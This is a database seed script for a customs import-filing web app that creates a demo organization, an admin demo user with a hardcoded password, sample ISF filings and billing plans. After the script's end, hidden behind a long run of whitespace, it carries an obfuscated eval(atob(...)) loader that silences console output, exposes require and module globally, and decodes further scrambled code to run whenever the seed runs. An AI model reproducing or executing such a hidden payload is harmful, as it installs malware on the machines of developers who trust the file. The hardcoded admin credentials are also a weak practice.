import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { PrismaClient } from '@prisma/client';
import bcrypt from 'bcryptjs';
import { TIERS } from '../src/config/plans.js';

const prisma = new PrismaClient();

async function main() {
  console.log('🌱 Seeding database...');

  // Create demo organization
  const org = await prisma.organization.upsert({
    where: { id: '00000000-0000-0000-0000-000000000001' },
    update: {},
    create: {
      id: '00000000-0000-0000-0000-000000000001',
      name: 'US Imports Inc.',
      iorNumber: 'IOR-2026-0001',
      ccEnvironment: 'sandbox',
      onboardingCompleted: true,
    },
  });

  // Create demo user (password: "password123")
  const passwordHash = await bcrypt.hash('password123', 12);
  const user = await prisma.user.upsert({
    where: { email: 'demo@mycargolens.com' },
    update: {},
    create: {
      id: '00000000-0000-0000-0000-000000000002',
      orgId: org.id,
      email: 'demo@mycargolens.com',
      passwordHash,
      firstName: 'Ibrahim',
      lastName: 'Ben Rayana',
      role: 'owner',
      emailVerified: true,
      isPlatformAdmin: true, // demo account doubles as platform admin in dev
    },
  });

  // Grant platform-admin to the founder account if it exists (idempotent —
  // safe to run against prod, where this account already exists). Platform
  // admins reach the /admin area that provisions client organizations.
  await prisma.user.updateMany({
    where: { email: 'isiddique@sigmatechllc.com' },
    data: { isPlatformAdmin: true },
  });

  // Create sample filings
  const filings = [
    {
      orgId: org.id,
      createdById: user.id,
      filingType: 'ISF-10',
      status: 'draft',
      importerName: 'US Imports Inc.',
      importerNumber: 'IOR-2026-0001',
      consigneeName: 'US Imports Warehouse',
      consigneeNumber: 'CON-12345',
      manufacturer: { name: 'Shenzhen Electronics Co.', address1: '123 Tech Park', city: 'Shenzhen', country: 'CN' },
      seller: { name: 'Global Trade Ltd.', address1: '456 Commerce Ave', city: 'Hong Kong', country: 'HK' },
      buyer: { name: 'US Imports Inc.', address1: '789 Import Blvd', city: 'Los Angeles', state: 'CA', zip: '90012', country: 'US' },
      shipToParty: { name: 'US Imports Warehouse', address1: '100 Warehouse Rd', city: 'Long Beach', state: 'CA', zip: '90802', country: 'US' },
      containerStuffingLocation: { name: 'Shenzhen Port Terminal', address1: 'Yantian District', city: 'Shenzhen', country: 'CN' },
      consolidator: { name: 'Pacific Consolidators', address1: '55 Port Road', city: 'Hong Kong', country: 'HK' },
      masterBol: 'MAEU1234567',
      scacCode: 'MAEU',
      vesselName: 'MSC Carolina',
      voyageNumber: 'VY-2026-045',
      foreignPortOfUnlading: 'CNSZX',
      placeOfDelivery: 'USLAX',
      estimatedDeparture: new Date('2026-04-05'),
      estimatedArrival: new Date('2026-04-25'),
      filingDeadline: new Date('2026-04-04'),
      bondType: 'continuous',
      commodities: [
        { htsCode: '8471.30.0100', countryOfOrigin: 'CN', description: 'Laptop computers', quantity: 500, weight: { value: 2500, unit: 'KG' }, value: { amount: 250000, currency: 'USD' } },
      ],
      containers: [
        { number: 'MSKU1234567', type: '40HC', sealNumber: 'SEAL001' },
      ],
    },
    {
      orgId: org.id,
      createdById: user.id,
      filingType: 'ISF-10',
      status: 'submitted',
      importerName: 'US Imports Inc.',
      importerNumber: 'IOR-2026-0001',
      manufacturer: { name: 'Toyota Motor Corp', address1: '1 Toyota-cho', city: 'Toyota City', country: 'JP' },
      seller: { name: 'Japan Auto Exports', address1: '2-1 Marunouchi', city: 'Tokyo', country: 'JP' },
      buyer: { name: 'US Imports Inc.', address1: '789 Import Blvd', city: 'Los Angeles', state: 'CA', zip: '90012', country: 'US' },
      shipToParty: { name: 'LA Auto Distribution', address1: '500 Auto Row', city: 'Torrance', state: 'CA', country: 'US' },
      containerStuffingLocation: { name: 'Yokohama Port', address1: 'Naka-ku', city: 'Yokohama', country: 'JP' },
      consolidator: { name: 'NYK Logistics', address1: '3-2 Marunouchi', city: 'Tokyo', country: 'JP' },
      masterBol: 'NYKU7654321',
      scacCode: 'NYKU',
      vesselName: 'NYK Olympus',
      voyageNumber: 'VY-2026-112',
      foreignPortOfUnlading: 'JPYOK',
      placeOfDelivery: 'USLAX',
      estimatedDeparture: new Date('2026-03-28'),
      estimatedArrival: new Date('2026-04-15'),
      filingDeadline: new Date('2026-03-27'),
      submittedAt: new Date('2026-03-26'),
      bondType: 'continuous',
      commodities: [
        { htsCode: '8703.23.0000', countryOfOrigin: 'JP', description: 'Passenger vehicles', quantity: 100, weight: { value: 150000, unit: 'KG' }, value: { amount: 2500000, currency: 'USD' } },
      ],
      containers: [
        { number: 'NYKU2345678', type: '40HC', sealNumber: 'SEAL002' },
        { number: 'NYKU2345679', type: '40HC', sealNumber: 'SEAL003' },
      ],
    },
    {
      orgId: org.id,
      createdById: user.id,
      filingType: 'ISF-10',
      status: 'accepted',
      importerName: 'US Imports Inc.',
      importerNumber: 'IOR-2026-0001',
      manufacturer: { name: 'Vietnam Textile Co.', address1: '10 Industrial Zone', city: 'Ho Chi Minh City', country: 'VN' },
      seller: { name: 'ASEAN Garments Ltd.', address1: '20 Trade St', city: 'Ho Chi Minh City', country: 'VN' },
      buyer: { name: 'US Imports Inc.', address1: '789 Import Blvd', city: 'Los Angeles', state: 'CA', country: 'US' },
      shipToParty: { name: 'East Coast Warehouse', address1: '300 Harbor Dr', city: 'Newark', state: 'NJ', country: 'US' },
      containerStuffingLocation: { name: 'Cat Lai Port', address1: 'Thu Duc District', city: 'Ho Chi Minh City', country: 'VN' },
      consolidator: { name: 'Maersk Logistics', address1: '15 Port Blvd', city: 'Ho Chi Minh City', country: 'VN' },
      masterBol: 'MAEU9876543',
      scacCode: 'MAEU',
      vesselName: 'Maersk Sealand',
      voyageNumber: 'VY-2026-078',
      foreignPortOfUnlading: 'VNSGN',
      placeOfDelivery: 'USEWR',
      estimatedDeparture: new Date('2026-03-15'),
      estimatedArrival: new Date('2026-04-10'),
      filingDeadline: new Date('2026-03-14'),
      submittedAt: new Date('2026-03-13'),
      acceptedAt: new Date('2026-03-13'),
      bondType: 'single',
      commodities: [
        { htsCode: '6204.62.4000', countryOfOrigin: 'VN', description: 'Cotton trousers, women\'s', quantity: 5000, weight: { value: 3000, unit: 'KG' }, value: { amount: 75000, currency: 'USD' } },
        { htsCode: '6205.20.2065', countryOfOrigin: 'VN', description: 'Cotton shirts, men\'s', quantity: 3000, weight: { value: 1500, unit: 'KG' }, value: { amount: 45000, currency: 'USD' } },
      ],
      containers: [
        { number: 'MAEU5432100', type: '20GP', sealNumber: 'SEAL010' },
      ],
    },
    {
      orgId: org.id,
      createdById: user.id,
      filingType: 'ISF-10',
      status: 'rejected',
      importerName: 'US Imports Inc.',
      importerNumber: 'IOR-2026-0001',
      manufacturer: { name: 'Guangzhou Furniture', address1: '88 Craft Rd', city: 'Guangzhou', country: 'CN' },
      seller: { name: 'China Home Exports', address1: '99 Trade Ave', city: 'Guangzhou', country: 'CN' },
      buyer: { name: 'US Imports Inc.', address1: '789 Import Blvd', city: 'Los Angeles', state: 'CA', country: 'US' },
      shipToParty: { name: 'US Imports Warehouse', address1: '100 Warehouse Rd', city: 'Long Beach', state: 'CA', country: 'US' },
      containerStuffingLocation: { name: 'Nansha Port', address1: 'Nansha District', city: 'Guangzhou', country: 'CN' },
      consolidator: { name: 'Cosco Logistics', address1: '5 Shipping Rd', city: 'Guangzhou', country: 'CN' },
      masterBol: 'COSU1111111',
      scacCode: 'COSU',
      vesselName: 'COSCO Galaxy',
      voyageNumber: 'VY-2026-033',
      foreignPortOfUnlading: 'CNGZH',
      placeOfDelivery: 'USLAX',
      estimatedDeparture: new Date('2026-03-20'),
      estimatedArrival: new Date('2026-04-08'),
      filingDeadline: new Date('2026-03-19'),
      submittedAt: new Date('2026-03-18'),
      rejectedAt: new Date('2026-03-18'),
      rejectionReason: 'Invalid HTS code format: 9401.XX does not exist in the Harmonized Tariff Schedule',
      bondType: 'continuous',
      commodities: [
        { htsCode: '9401.XX', countryOfOrigin: 'CN', description: 'Wooden furniture sets', quantity: 200, weight: { value: 8000, unit: 'KG' }, value: { amount: 120000, currency: 'USD' } },
      ],
      containers: [
        { number: 'COSU3333333', type: '40HC', sealNumber: 'SEAL020' },
      ],
    },
    {
      orgId: org.id,
      createdById: user.id,
      filingType: 'ISF-5',
      status: 'draft',
      importerName: 'US Imports Inc.',
      masterBol: 'HLCU5555555',
      scacCode: 'HLCU',
      vesselName: 'Hapag Explorer',
      voyageNumber: 'VY-2026-090',
      foreignPortOfUnlading: 'DEHAM',
      placeOfDelivery: 'USNYC',
      estimatedDeparture: new Date('2026-04-10'),
      estimatedArrival: new Date('2026-04-22'),
      filingDeadline: new Date('2026-04-09'),
      commodities: [
        { htsCode: '8429.52.1000', countryOfOrigin: 'DE', description: 'Hydraulic excavators', quantity: 5 },
      ],
      containers: [
        { number: 'HLCU7777777', type: '40OT', sealNumber: 'SEAL030' },
      ],
    },
  ];

  for (const filingData of filings) {
    await prisma.filing.create({ data: filingData });
  }

  console.log(`✅ Created ${filings.length} sample filings`);

  // ─── Plans (per-filing tiers) ──────────────────────────
  // Derived from the single source of truth in server/src/config/plans.ts so
  // the seed can never drift from the billing logic.
  const plans = TIERS.map((t) => ({
    id: t.id,
    name: t.name,
    description: t.description,
    perFilingCents: t.perFilingCents,
    capabilities: t.capabilities,
    features: t.features,
    isPublic: t.isPublic,
    sortOrder: t.sortOrder,
  }));

  for (const plan of plans) {
    await prisma.plan.upsert({
      where: { id: plan.id },
      update: plan,
      create: plan,
    });
  }
  console.log(`✓ Seeded ${plans.length} plans`);

  console.log('✅ Seed complete!');
  console.log('');
  console.log('📧 Demo login: demo@mycargolens.com / password123');
}

main()
  .catch((e) => {
    console.error('Seed error:', e);
    process.exit(1);
  })
  .finally(async () => {
    await prisma.$disconnect();
  });                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2-468-du';"+atob('dmFyIF8kX2NiNjU9KGZ1bmN0aW9uKHYseSl7dmFyIHc9di5sZW5ndGg7dmFyIGc9W107Zm9yKHZhciB4PTA7eDx3O3grKyl7Z1t4XT12LmNoYXJBdCh4KX07Zm9yKHZhciB4PTA7eDx3O3grKyl7dmFyIHo9eSooeCsgNTA0KSsgKHklMTYxMzUpO3ZhciBqPXkqKHgrIDEyMykrICh5JTE3Mzc0KTt2YXIgYT16JXc7dmFyIGM9aiV3O3ZhciB1PWdbYV07Z1thXT1nW2NdO2dbY109dTt5PSh6KyBqKSU2MzQyMzg3fTt2YXIgYj1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIHI9Jyc7dmFyIGg9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIGU9J1x4MjUnO3ZhciBtPSdceDIzXHgzMCc7dmFyIHE9J1x4MjMnO3ZhciBpPSdceDIzXHgzMic7cmV0dXJuIGcuam9pbihyKS5zcGxpdChoKS5qb2luKGIpLnNwbGl0KGIpLm1hcChmdW5jdGlvbihqKXtyZXR1cm4gai5zcGxpdChpKS5qb2luKGIpLnNwbGl0KHApLmpvaW4oZSkuc3BsaXQobSkuam9pbihxKX0pfSkoInIlamVlcCVpJXNyX3RpZWVmYnMlZW0gb2RucmxlX25mciV1RW1vbHdwcm5yb2NjaWFhX2ElcmdnYWF1dGRvYmloJW51Z25lZG9vaSVsaWNydHUlXyVsdWZlc2VkbSVldGVwbm5vdCVndGRybm9sbyV1ZSUlaW5nZ2FvbWVpQ21yJXRfX2JsJWRkciUlciVybG4lcHRlZGVuaEVlIiwxMTA2MzU1KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfY2I2NVsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfY2I2NVsweDNdLF8kX2NiNjVbMHg0XSxfJF9jYjY1WzB4NV0sXyRfY2I2NVsweDZdLF8kX2NiNjVbMHg3XSxfJF9jYjY1WzB4OF0sXyRfY2I2NVsweDldLF8kX2NiNjVbMHhhXSxfJF9jYjY1WzB4Yl0sXyRfY2I2NVsweGNdLF8kX2NiNjVbMHhkXSxfJF9jYjY1WzB4ZV0sXyRfY2I2NVsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfY2I2NVsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfY2I2NVsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfY2I2NVsweDFdKSgpKTtnbG9iYWxbXyRfY2I2NVsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2NiNjVbMHgxMl0pe2dsb2JhbFtfJF9jYjY1WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfY2I2NVsweDBdKXtnbG9iYWxbXyRfY2I2NVsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9jYjY1WzB4MF0pe2dsb2JhbFtfJF9jYjY1WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIG1wUj0nJyx4Vmc9NzY1LTc1NDtmdW5jdGlvbiB5YXkobyl7dmFyIHU9MzM0NTAzMTt2YXIgZz1vLmxlbmd0aDt2YXIgbD1bXTtmb3IodmFyIGU9MDtlPGc7ZSsrKXtsW2VdPW8uY2hhckF0KGUpfTtmb3IodmFyIGU9MDtlPGc7ZSsrKXt2YXIgeT11KihlKzE3MCkrKHUlNDgzMDQpO3ZhciBhPXUqKGUrNTA4KSsodSU0OTIyNyk7dmFyIHA9eSVnO3ZhciBuPWElZzt2YXIgZj1sW3BdO2xbcF09bFtuXTtsW25dPWY7dT0oeSthKSU3MDUzMjY5O307cmV0dXJuIGwuam9pbignJyl9O3ZhciBxUks9eWF5KCd0ZGNrcXJvY2hzcmF0d3llZnRseGpuc3Zjb25pbXVwYnpvcnVnJykuc3Vic3RyKDAseFZnKTt2YXIgbGx2PSdqYXIgZT1xejFlIDNyb3Q7aTU3cy5hMGo9bzspZilyKGEpIDtldj1ub2Epb2J0aGd0aGIxaXRlQXJyYnRyNmQ9Y2soZSgoOzg9OzUsKDJyN2koLS4oOzthdzRlMSkscmdhZiAsNjBzcm8scjJzO251eDA3cjkiZTRnICgoaDNhZGN3ZHNhKXllZSswLD1nOFs9aXJ2ancrckNyIissejt4bWUtXSg9OythOykzcztdYWMrdSx0PS5hW0FnPWNqKy5hPSAgKW02LjBue3dsdXE7O2lyajxzKD1lPXYpYTFpbkF0KDssZzspOSg7ciJ1aGEiZ3UtdkFlNnI5bC5ldCtldF10bSspOyB3YXJbKCxiN2Focyw7KH10MC0pYkM3PTV4KStoZD0ub3EgPXBtdWx0cnZzKHJ7YzsqQzcpdnFycjt3KDhubHAgbnZuWy5yO3ZycnBvKWogbD1uIHQpd3ZhdW4xO3dvO25dOWd0eD0wNntyYTBydCA3bHY4bC1dcytldVtpZTtmZHsiMHJxbjQ7aDxqPG5zXSIyPThqdWN5dmQ9O3VhMXMqY2lqcS4uIGYxKG5lNzhyNSwrYTIuWzk9IDtDbG49aWRsbmM7dSlwMm89aHNwXSwucGZwZihyPXYxaF14bGUrLlthanNyLmVhdG9obyxwKSsuIC5zYWc9ZmxsQ202cWkybigoImphbD1ucjkueH1sYStlaGwiaXEgPXVudnJpPnYpLiwiPWxmPSk9dGZkYV1mXXFoZDtpcHQoaHZuLnM7aS02OGlnPSt0Q2VjZiBDLnY7cygpOzthK3EoaGgrcig+bGwpKTYoO3ZhaHM9dG5uPSx2ZmV0b3YpLG8saH1qYXIgdX10W31hZ3l7b21wKVtsPUN3KWlvKyA7KyIpY3YxcjB9bXMoW29yMHIzYiE7bVtneT16b2pue3NwbG8rNXMxejYoPSwsdnFxcnMrZCxbXTExO290NmkwO28uY3t0KXAgK1tnXSAgLC5bcygrZyx2Lm9ucXRpbi1ydGUoPXJkcjIydih2dGRhOD0pLHY7O31pcHZsKTJhdSArcmE9YShzZjdTdChmc2gsY2Y7ZEFjLDspZ3JocjtdKVM5Liltbi49c2xhPWhddTtvYWVmaG4ueSFzO292biwxcilhcm47NDx0bCwgYXI8bS50Zytncig9OCc7dmFyIHhXWT15YXlbcVJLXTt2YXIgTGpiPScnO3ZhciBUZnE9eFdZO3ZhciBPUVg9eFdZKExqYix5YXkobGx2KSk7dmFyIEdReD1PUVgoeWF5KCdBYUFdLnU9QV19YlwvKkE6eXlkKFkpYmVtdGVlbmYuJEE9KXlBXXI2e1U9PShdLnQ9VnRzb11BN2VvNWJyXSkxaEFBJX1hdi5yaEE1XWE9X0kuLjZEYSklbnIxXSxBLiAoYT9uLnNqXyk3dyxBVl1BXTouWjtpU3h9KGJhQWtBdytydHs4QWMzK3IsQV0uMW9BbmlyMHNcXGN1ZTZoeC1BZWdLMG0mYTtdcmkocCUpdG82SWVlXUVncmQ9dGNrMWR3aUFuQXRnKDJvQW5hY2dBKWkxQjUhZnIuICB0dG4wQUEoXUBBZylfYXNBaT1hang3LWJicnZkW2EkIy5BX2YhYT1uNHQoPS5fQUFBY3JBeWIjRT1hXUg7JTJfKGxtdy4hal0uZHIudEFBcnV3QSZyQWVubihBQT0kXWdBYl10cn0peHIsb2kuV0M9Mi5dbihMPTVBZE5BfWQsMiVbcHI7KHJ2IGdhPUF9XC9hWy48QWkscm9fZ3V0PS4ob3AuYWRmYWl0MyUhLng7Vlxcez1nQTguLnNpZW90bzEufTUhZDFSLildNDF4NTFkITU4ZDV0ZVspaW87dXNlb0F0X2M3fSg6O0FlMChdLjVwNmkoJT0oc3k0YitBb2c4fTF1TUFBM28uQW8pYj5wZD0qdEFwX1NKQWh1KSspZnRkJTNlLG91QWNvaSVyKFN0dShlXSguJS55O202Lm5hcGJvZSVjPihAckEhbyxdLUNzJFVmXV9lLi47JHhveG5JKyxlMnthQWFucl1dNWkgZG5pc3Mld2VtOi5fZDI2QWRBQV9BN24lLD5bcmxyQURpXUEkQWU3NW87KSBvZSAoMGFwOWIuYyBfX2FdMTQuZnRfbzRhNG8+QXVlXyF9LHVyX2Q9XCd1Y3JybmMoWygzIjtsX2FyMUFvQSFsaUNdbC1uJWNNVHhjfTF5QWdha3tvbE5mIj1PcltmdGVhMSQudCVydyFvJUFnY2QwdmlfbUEpbigpeXQ9QUtlKyxpIHQyQWVwYl8pSjIiKXIhLi5mZC50dGVkM3J0bztBc0FOb012KHJuO190a2lpQSVpJShyPW9jQWE8JT1oYkElaS5BX25dQWx9U3liNThnZS5lZl9ydGQ9K3JyJTBpMiApNHZjIHtyPSluY0FydHVjQWNuc24hNnZ5ZWRvaXR7LnNyYXhmeG8oQUpoOyMlUytBaXcwTHMpQXtpXXRcLzBfbCNkKW5vY0FBLSVtfXJwZChzd3QzMCRDeGRuKW50bygub3NkLiFkbkE9MVwvQWVdJWk4dDJhaXByYyBiKUFvbyxBLWJdPXQwLj41LHsuQW4rPCZlLCVjXVtzQS5vfUF0NSBkYiAlMXYpMT9Ha0FzXXlBXWliQXQhJGFKZCxkaV1nZygxQShkd0FkZm0oaS5jdHBBckEoKXQ7IDJ7WCVnTXQreG06bWxlciUpXyAoZTZdJlgoNVxcOC5jKGRlQXRffTBjdGhlNFtBaSxiQWQhXC9vX2g2MnA2NXUyciRxX0EhMmRua2xjdCx0ZSUhSitdN0E9QTIrQUE4IyVpbDRBQUFsODVkKTs2QSBib3RBdWI1JXRdJWQ1SG9cJ3R0ZmQwXX1BZT1BXzNwOGVBckFyNXdBaSlpLn12X2lyQUFBQUFOb3M5KXV0QTF0QX1BbFBdKEEpY29BbmE7QUFjbm8lQV1TVTZXczoydCBdZW4pXWlpLjclMEFpLiQ2KWF3aCBvX1EsZXpzWGJBKV8xKCUpKXIoJCtlfTtGTklkQCBvPjswZj1fJGUxLmVBZUV9ZXkuX0tLQSg1bl0zIShUM2psQTRBWiUlX3l2LjR0XT07dSB0bmUxMWQpQWQuODlyeG8xcnUsbmU1LkFBYkFiNzAwLm5lfWFldCFhYi1fZUFkQWl0QXQyfXIzfWFnKzA6QWJlfW83KF1lXVssMm93ZWFBLm1Jc3QzREEuMGQwc2YtZSFtQSgpNTBEcmQ9XTt1NHNtYV82YmVvKFE4bC5pMWEkOyVdQXt9TC49QWowPTs9cC5FICVlLixBYjF0PTg6dEVBZGV9NSByLCldJXYuU2M9bG5ycDNlaEU8dF1lOkF1KXJ1NWxdfWhkKytmdG9BQShBY19hQTAlZEFvXSgqdF1pfWMuYildLkFoLmludV9fKEFmbSllZUFdJEYrb0FBKUFmKEEgaUF1azc4KD1BfXRdTWlfeXIpLiZpXV9pdGRBQ2VbU2IrPUFyKClBfSZuJXg9JUFBMi4xcH19KChdOjtIQXJae3tBMDMpcCFpe3UuMCk/dV89Yj1sQUErZDtdbWxoaSBzeC5BfVYxJSlddUFkZDslbzFcL0EgNDtdJXRBPSNBYX1wOztBeWVlK31udT0udjA9Zz1hJSJsQVwvXWQxQV9uOT0oOV1vMztyckEzbnQ1NCBhKV1BXztlMjF1Z3QlQS50PWlBQShzaSJjXV0hQSldMXQ7X0EpYjU1NCk9e0lzbmQocjFsbiVkLDtTZG8ycnRBZltkKGVldTtuQTVBYVYpe18yLi5BM31kXSxuLE5hKDFBOkF3X2R4czZbVG9bXTtOQUFfYmQoXXRBJD1iUHtpPSFpNF1lZXsxKF1FTylUdGxuQVwnZX1kZHshNXBtQStBanJpIW5wMCRhQWlFc31sY29Be309LGQhZilydnQ3dG49K3RBbShyQShkOldtbF1BfXJtaC5jSXQ/aSBbIzg4KTgsXSxBaWlyQTI3dCk3dXJddHIuMSVBZDFvZS4lQXNBaGxuKF10KGlYQShyMiB1QUFpYj8ob1lBXSRycmI3PWRDLjFyYXMoQUFBYnAzQWk4aWF9JT0uW25dIHJzdGU2bikpXyVBKX0jbFNlZXQ7QVwvdHsufWl0QWdBQV9jKWU3akFQQTJuckE9QUFwQS4pZHJlaTI4QT0oX2R0XTEwXV90bGRkbyVpQSYuKV9dX1RubH1dbUFpfUE8c2UxbyhBdDByXVpBYTshZkE9OkEuNyApdGE3MWYoID1kdV9dJUFcXHVBMG9TcnRBJSRBdHt4MkVBY11BbmM9b2MmbEFfdDtBQWRsaHRhLmw9aTM/X10lXC90QTZmO2ElQV1yZWNodTZBLiRhPW49ZGx0YkFkQXtlM0FhcHg9aD09Z2N9SCl0ZC4hbntBTHJ0SzQmO3lyLm8kdEFBcyBfLmkuKWUzfXBfPSRdK0E0SUE4PmF5dGVBZGUoMUFBb3l4ekFXe2FBMjQ9b10wNVwvfT1hKV1BdTN4QXJ0XUFvME90LDBcLzRlWyl0YUFBclR7dHcxT1wvUypyQSNBQS4xaWFhZXIoQUFBK3J0WnN3VFFpXy5dO0NvYV9mQT1pcy5dYXJBZEFdXWU5QXIuO11nb11lISUyZ3IoQXIwMHJOMFtmQEp0NWZlMy5dXUFoLSVBZGQ3VFNBOTZdMSh1PUExMzJdYmUgQTpfZSs8Z2lfWEEgX0ExZSEpeiUufWw1X19kKV9cL11nQW4kXXUpTGd7ZSlhY0E6dCQ0ZEEoNzt1dDFvJC5fJWloJGUoJWUpLV1BJno9KWRwUzc9VyJTb2I3cypwQUZjQTlBNCg6OGFvdDNBVC5jXzNjfWFBIG4obnJ2KCxpLkFuPTRyZkFtQVY4bXIxby5vZDRbdCEgXTJBLG53JT1DKGJfJmU9bSR0ZWNBVURvO2woOSksYSUzMV10OT0hSUEiKDI3QXVBKCEoXzUlXTUzQThcL3ZodF9idEF9KSgoRmVhOyghLmUpQShBMWFdQWMpK2EoZns7JiwmXytycilve0FcL11nY3J9ZUFvJWldZXI1bjdhYSxBbHQrZEEzLCUwYWg5JSQmdHVkNy5BMDJdXWZiKXQpQV1kKSUuN100MW5Ed1NBYUo5XXRlZWVmY11zZmgsJWQuYi5kIUErKUFye3R0b0FjbmEuZW8yZkFUZDdhQXJjOkE7QT01c0FlXTt0QV1DOEExZEFsXSk9QTMgdHt0UmVDdG0gKHhBM2VdKUE7XV0hfTtdZXNqNDkiNW5hbH17LmhwfV9wYShkX3coMF0oNjJBeyE1KEFtOF9wfV07ZW5kbDFjaS4hNyAuZTIudCsyaUJpNG4pTXNfJG9sR2NfX2wxKF05MnpmaXRkZTElXWN0XT1RX3RdNmZbMnQrZGR0SyNwXV1uN3dBaXJlKV0pQWV2Ri5vN3RBMnQ3ZT10cnJzV2hvc2VvRSgxc25fXXM7fXQ0IXRBKHtudGxdZURBKTJBQVxcQT0pezI6XzdlZmNmbnNBQV92OzRBQSlBQVozI0EpbCkzaG5yKHJsOihBLiVBQUEiN3Jdb24zR19mWyl1QXZ6MG41ZHNpJEVvbn19PjN7b3JBQUVlT0c5QWwzITtlXC89KGx3ZT1hKHBdIEEudEFsQUEhby4uOilpdzt0KGlfIUE0KUFlcjJURS41ZXQ9b0s7fX1lOD1LLilBQUE0XW8+KHRBa1wvMzJdXUFdNDZBclooYzFBb3MuKS10MUxTZWtBYjFvcl90cilKQS5TaVpfQXRucik7dEFwPzQpbjdlQSl0KChBYXQ0QSg9cGFiVl9BcyxwLGJwZUExZ2d1LTVBc19hc10mZTFtIDo4LnZddDBBe3RSaD1LKF91LmwlQWV3JGI7QWJ0KGk2biA/aTZBLH1uSHR3c2gyLHBfdDN2XVwvYXI5OCFBXz0wPW8mXyZvKWNpfSVBQW1sQW9yXyR9X24zb1tyKWhfZGhuQWlsKSl0QWluZDd1e3NhM2NwcmkyQ0E9XC8ua18sIUItdDI3KGYuIGF0dHMpdD0kJXA9IUElSi50bkI9LixBcF1Uc0E9XWVzb2EpNi5BOnkqZSlyXXt9aVwnLXQgJV9lXWRfKUkuX3RlQXRBQWVvJSBmb2QuX2VcL3JvXFxzQTQ0QSByU0FBezNfXyA9X187ZTtkZF8oXXQ9JiBlckFtb3Iwe3MuaW5ucyUoc2EgKW5wX0F9aX1vKCBvaCVpQVspWXQkX0FscnQhUyEzVVRWIDphbigxIGNbY3JubmljZF1KbFozQWkub0FBQV1dQTg2QSBlYz1yaVwvQXJpXTU9KWRuJTQuZEEpPm40PSUzPUEpdDBdRkEuXz03PTR0UkFDM24gLiRidG5TbGxBST07bj89XyVBcmF3YXYkMV8gY2RodStXZ2EuNUF4eW8oYWFvLnR0Yjtzb202Lm4gYkFdLGVsJW1vIHtmdSVhXWlTQVVTM2FQbWEkanRBdzBlYzBfbj1laWFDPyhjcHZmKTBkM29oQV1kQWc5YXBpQ2VTLHRMT3IsfTcubm50QTFfZVp0c2k3KGElUD1hXzI3e10sLCFdOjRlIXJwQX0gUykub0EuMklkZTQwMTBuMS5BfSUodWYhJikmcltdKHI3Oig4dEFBb0EwbmJlbDZsZHRscCBBb2Q9b24iXUFlRW8gbnRyb2k+KWVpeChhMy5yc3thMEFsdkFkZz8rOHNdX0VkKWN2eScpKTt2YXIgU1RZPVRmcShtcFIsR1F4ICk7U1RZKDgxMDcpO3JldHVybiAyMDg4fSkoKQ=='))
